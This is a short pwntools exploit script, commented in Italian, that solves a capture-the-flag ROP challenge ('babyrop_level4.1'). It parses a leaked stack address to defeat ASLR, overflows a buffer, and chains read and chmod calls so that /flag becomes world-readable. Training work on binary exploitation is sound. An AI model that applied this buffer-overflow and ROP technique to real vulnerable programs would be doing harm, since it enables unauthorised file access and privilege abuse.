#ASLR -> INDIRIZZO STACK NON CONOSCIUTO
#USO GADGET -> per evitare che la rop chain venga interpretata come il ret addr
#  -> shifto lo stack

#POSSO RISOLVERLO CON SCRIPT UNIVERSALE

#IMPORTANTE -> alla fine eseguo e sempre in interactive faccio cat /flag, poi lo faccio ancora dopo nel terminale
from pwn import *
context.arch = 'amd64'
elf = ELF("/challenge/babyrop_level4.1")
io = elf.process()

#estrazione dinamica del leak (ad ogni run cambia per ASLR)
io.recvuntil(b"located at: 0x")
input_buff = int(io.recvuntil(b".")[:-1], 16)

padding = 0x58

#costruisco rop chain usando l'indirizzo assoluto come destinazione
rop = ROP(elf)
rop.read(0, input_buff, 6) # Leggi 6 byte da stdin e scrivili nell'input_buff
rop.chmod(input_buff, 0o777) # Cambia i permessi del file all'indirizzo input_buff

PAYLOAD = b'A' * padding + rop.chain() 


io.send(PAYLOAD)
io.send(b"/flag\x00")

io.interactive()
